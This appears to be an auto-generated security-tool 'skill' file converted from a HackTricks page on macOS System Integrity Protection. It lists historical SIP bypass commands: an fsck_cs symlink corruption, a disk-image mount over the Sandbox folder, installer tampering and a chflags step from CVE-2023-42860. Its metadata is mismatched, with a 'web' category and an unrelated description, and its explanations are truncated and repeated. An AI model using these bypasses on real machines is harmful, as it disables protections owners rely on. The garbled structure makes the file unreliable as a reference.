---
id: challenge-macos-sip-f4ca6d
name: macOS SIP
description: It was discovered that it was possible to swap the installer package after the system verified its code signature and then, the system would install the malicious package instead of the original. As these actions were performed by system_installd, it would allow to bypass SIP.
category: web
triggers: [macos sip, path_traversal, unknown, macos, sip]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-8aa31b260889
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS SIP

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8aa31b260889.json` (`TECH-724D3E029951827A`)
**Source validation:** `imported`

## When to use

- macOS SIP
- path_traversal
- Unknown

## Steps

### 1. **Basic Information**

System Integrity Protection (SIP) in macOS is a mechanism designed to prevent even the most privileged users from making unauthorized changes to key system folders. This feature plays a crucial role in maintaining the integrity of the system by restricting actions like adding, modifying, or deleting files in protected areas. The primary folders shielded by SIP include: /System /bin /sbin /usr The rules that govern SIP's behavior are defined in the configuration file located at /System/Library/Sa

```bash
/usr
* /usr/libexec/cups
* /usr/local
* /usr/share/man
```

### 2. **Basic Information** (command 2)

System Integrity Protection (SIP) in macOS is a mechanism designed to prevent even the most privileged users from making unauthorized changes to key system folders. This feature plays a crucial role in maintaining the integrity of the system by restricting actions like adding, modifying, or deleting files in protected areas. The primary folders shielded by SIP include: /System /bin /sbin /usr The rules that govern SIP's behavior are defined in the configuration file located at /System/Library/Sa

```bash
ls -lOd /usr/libexec/cups
drwxr-xr-x  11 root  wheel  sunlnk 352 May 13 00:29 /usr/libexec/cups
```

### 3. **Basic Information** (command 3)

System Integrity Protection (SIP) in macOS is a mechanism designed to prevent even the most privileged users from making unauthorized changes to key system folders. This feature plays a crucial role in maintaining the integrity of the system by restricting actions like adding, modifying, or deleting files in protected areas. The primary folders shielded by SIP include: /System /bin /sbin /usr The rules that govern SIP's behavior are defined in the configuration file located at /System/Library/Sa

```bash
ls -lOd /usr/libexec
drwxr-xr-x  338 root  wheel  restricted 10816 May 13 00:29 /usr/libexec
```

### 4. SIP Status

You can check if SIP is enabled on your system with the following command: If you need to disable SIP, you must restart your computer in recovery mode (by pressing Command+R during startup), then execute the following command: If you wish to keep SIP enabled but remove debugging protections, you can do so with:

```bash
csrutil status
```

### 5. SIP Status (command 2)

You can check if SIP is enabled on your system with the following command: If you need to disable SIP, you must restart your computer in recovery mode (by pressing Command+R during startup), then execute the following command: If you wish to keep SIP enabled but remove debugging protections, you can do so with:

```bash
csrutil disable
```

### 6. SIP Status (command 3)

You can check if SIP is enabled on your system with the following command: If you need to disable SIP, you must restart your computer in recovery mode (by pressing Command+R during startup), then execute the following command: If you wish to keep SIP enabled but remove debugging protections, you can do so with:

```bash
csrutil enable --without debug
```

### 7. [fsck\_cs utility](https://www.theregister.com/2016/03/30/apple\_os\_x\_rootless/)

A vulnerability was identified where fsck_cs was misled into corrupting a crucial file, due to its ability to follow symbolic links. Specifically, attackers crafted a link from _/dev/diskX_ to the file /System/Library/Extensions/AppleKextExcludeList.kext/Contents/Info.plist. Executing fsck_cs on _/dev/diskX_ led to the corruption of Info.plist. This file's integrity is vital for the operating system's SIP (System Integrity Protection), which controls the loading of kernel extensions. Once corrup

```bash
ln -s /System/Library/Extensions/AppleKextExcludeList.kext/Contents/Info.plist /dev/diskX
fsck_cs /dev/diskX 1>&-
touch /Library/Extensions/
reboot
```

### 8. [Mount over SIP protected folders](https://www.slideshare.net/i0n1c/syscan360-stefan-esser-os-x-el-capitan-sinking-the-ship)

It was possible to mount a new file system over SIP protected folders to bypass the protection.

```bash
mkdir evil
# Add contento to the folder
hdiutil create -srcfolder evil evil.dmg
hdiutil attach -mountpoint /System/Library/Snadbox/ evil.dmg
```

### 9. [Upgrader bypass (2016)](https://objective-see.org/blog/blog\_0x14.html)

The system is set to boot from an embedded installer disk image within the Install macOS Sierra.app to upgrade the OS, utilizing the bless utility. The command used is as follows: The security of this process can be compromised if an attacker alters the upgrade image (InstallESD.dmg) before booting. The strategy involves substituting a dynamic loader (dyld) with a malicious version (libBaseIA.dylib). This replacement results in the execution of the attacker's code when the installer is initiated

```bash
/usr/sbin/bless -setBoot -folder /Volumes/Macintosh HD/macOS Install Data -bootefi /Volumes/Macintosh HD/macOS Install Data/boot.efi -options config="\macOS Install Data\com.apple.Boot" -label macOS Installer
```

### 10. CVE-2023-42860

As detailed in this blog post, a postinstall script from InstallAssistant.pkg packages allowed was executing: and it was possible to crate a symlink in ${SHARED_SUPPORT_PATH}/SharedSupport.dmg that would allow a user to unrestrict any file, bypassing SIP protection.

```bash
/usr/bin/chflags -h norestricted "${SHARED_SUPPORT_PATH}/SharedSupport.dmg"
```

### 11. Check Snapshots

The command diskutil apfs list lists the details of the APFS volumes and their layout: Container disk3 966B902E-EDBA-4775-B743-CF97A0556A13 APFS Volume Disk (Role): disk3s1 (System) Name: Macintosh HD (Case-insensitive) Mount Point: /System/Volumes/Update/mnt1 Capacity Consumed: 12819210240 B (12.8 GB) Snapshot Mount Point: / Snapshot Sealed: Yes [...] Volume disk3s5 281959B7-07A1-4940-BDDF-6419360F3327 Mount Point: /System/Volumes/Data Capacity Consumed: 412071784448 B (412.1 GB) Sealed: No In

```bash
csrutil authenticated-root status
Authenticated Root status: enabled
```

**Expected:** output it's possible to see that user-accessible locations are mounted under /System/Volumes/Data.

### 12. Check Snapshots (command 2)

The command diskutil apfs list lists the details of the APFS volumes and their layout: Container disk3 966B902E-EDBA-4775-B743-CF97A0556A13 APFS Volume Disk (Role): disk3s1 (System) Name: Macintosh HD (Case-insensitive) Mount Point: /System/Volumes/Update/mnt1 Capacity Consumed: 12819210240 B (12.8 GB) Snapshot Mount Point: / Snapshot Sealed: Yes [...] Volume disk3s5 281959B7-07A1-4940-BDDF-6419360F3327 Mount Point: /System/Volumes/Data Capacity Consumed: 412071784448 B (412.1 GB) Sealed: No In

```bash
mount
/dev/disk3s1s1 on / (apfs, sealed, local, read-only, journaled)
```

**Expected:** output it's possible to see that user-accessible locations are mounted under /System/Volumes/Data.

## Placeholders to review

`SHARED_SUPPORT_PATH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
